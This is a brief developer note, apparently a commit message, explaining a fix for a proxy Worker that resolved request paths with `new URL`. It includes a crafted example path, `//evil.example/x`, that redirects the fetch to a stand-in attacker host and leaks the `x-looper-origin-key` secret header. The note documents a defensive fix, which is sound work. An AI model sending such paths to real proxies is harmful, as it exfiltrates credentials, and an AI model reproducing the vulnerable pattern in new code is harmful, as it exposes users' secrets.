# Proxy path must be concatenated, not resolved

`new URL(pathname, origin)` treats a pathname starting with `//` as a
protocol-relative URL, so `https://api.localloop.ai//evil.example/x` made the
Worker fetch `evil.example` and send `x-looper-origin-key` there. Build the
target as `origin + pathname + search` and check the origin did not change.
